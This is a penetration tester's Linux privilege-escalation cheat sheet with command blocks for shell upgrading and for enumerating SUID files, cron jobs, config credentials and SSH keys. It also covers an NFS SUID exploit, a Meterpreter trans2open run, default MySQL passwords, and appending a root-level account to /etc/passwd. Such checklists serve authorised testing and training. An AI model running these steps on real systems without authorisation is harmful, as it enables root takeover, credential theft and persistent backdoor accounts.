
## Checklists
- [ ] Swiss Key Repo
- [ ] Winpeas (even with admin)
- [ ] BloodHound (Check Object Information RBCD)
- [ ] Manual Enumeration
- [ ] Ligolo Forwarding (Alt: Add SSH keys)
- [ ] Password Reuse (zip, users etc , any)
- [ ] Whoami/Priv -- Sudo -l
- [ ] Check for other WebPorts running service, sql etc
- [ ] ls -lsaht(hidden Files) 
- [ ] Pspy
- [ ] Home Directories owned by you (Can replace and run)
- [ ] SymLink

# S1REN's Linux Privilege Escalation Checklist

## Initial Shell Upgrade
```bash
python -c 'import pty; pty.spawn("/bin/bash")'
```
```
python3 -c 'import pty; pty.spawn("/bin/bash")'
```
```
export PATH=/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin:/usr/games:/tmp
```
```
export TERM=xterm-256color
```
```
alias ll='ls -lsaht --color=auto'
```
### USE LL ONLY 
Background shell
Ctrl + Z
```
stty raw -echo ; fg ; reset
```
```
stty columns 200 rows 200
```


## Various Capabilities
```bash
which gcc
which cc
which python
which perl
which wget
which curl
which fetch
which nc
which ncat
which nc.traditional
which socat
```

## Compilation (Back Burner)
```bash
file /bin/bash
uname -a
cat /etc/*-release
cat /etc/issue
```

## Architecture
```bash
file /bin/bash
```

## Kernel
```bash
uname -a
```

## Issue / Release
```bash
cat /etc/issue
cat /etc/*-release
```

## User Privileges
```bash
sudo -l
ls -lsaht /etc/sudoers
```

## User Groups
```bash
groups <user>
```

## Environment Variables
```bash
env
```

## User Enumeration
```bash
cd /home/
ls -lsaht
```

## Web Configs with Credentials
```bash
cd /var/www/html/
ls -lsaht
```

## SUID Binaries
```bash
find / -perm -u=s -type f 2>/dev/null
```

## GUID Binaries
```bash
find / -perm -g=s -type f 2>/dev/null
```

## File Capabilities
```bash
getcap -r / 2>/dev/null
```

## Process Monitoring
```bash
cd /var/tmp/
chmod 755 pspy32 pspy64
./pspy32
./pspy64
```

## Network Enumeration
```bash
netstat -antup
netstat -tunlp
```

## Processes Running as Root
```bash
ps aux | grep -i 'root' --color=auto
```

## MySQL Access
```bash
mysql -uroot -p
# Try:
# root : root
# root : toor
# root : 
```

## /etc Directory Review
```bash
cd /etc/
ls -lsaht
ls -lsaht | grep -i '.conf' --color=auto
ls -lsaht | grep -i '.secret' --color=auto
```

## SSH Keys
```bash
ls -lsaR /home/
```

## Other Interesting Directories
```bash
ls -lsaht /var/lib/
ls -lsaht /var/db/
ls -lsaht /opt/
0ls -lsaht /tmp/
ls -lsaht /var/tmp/
ls -lsaht /dev/shm/
```

## File Transfer Capability
```bash
which wget
which curl
which nc
which fetch
ls -lsaht /bin/ | grep -i 'ftp' --color=auto
```

## NFS Exploitation
```bash
cat /etc/exports
mkdir -p /mnt/nfs/
mount -t nfs -o vers=<version> $IP:<NFS Share> /mnt/nfs/ -nolock
gcc suid.c -o suid
cp suid /mnt/nfs/
chmod u+s /mnt/nfs/suid
su <matching user>
```

## Writable Locations
```bash
/var/tmp/
/tmp/
/dev/shm/
```

## File System Mounts
```bash
cat /etc/fstab
```

## Port Forwarding with Meterpreter
```bash
meterpreter> portfwd add -l 139 -p 139 -r [target host]
meterpreter> background
use exploit/linux/samba/trans2open
set RHOSTS 0.0.0.0
set RPORT 139
run
```

## /etc/passwd Write Privilege
```bash
openssl passwd -1
# Example: i<3hacking
echo 'siren:$1$/UTMXpPC$Wrv6PM4eRHhB1/m1P.t9l.:0:0:siren:/home/siren:/bin/bash' >> /etc/passwd
su siren
id
```

## Cron Jobs
```bash
crontab -u root -l
cat /etc/crontab
ls /etc/cron.*
```

## Files by Specific User
```bash
find / -user bob 2>/dev/null
```

## Mailboxes
```bash
cd /var/mail/
cd /var/spool/mail/
ls -lsaht
```

## Useful Tools
```bash
https://github.com/carlospolop/privilege-escalation-awesome-scripts-suite/tree/master/linPEAS
https://github.com/liamg/traitor
https://gtfobins.github.io/
https://github.com/DominicBreuker/pspy
```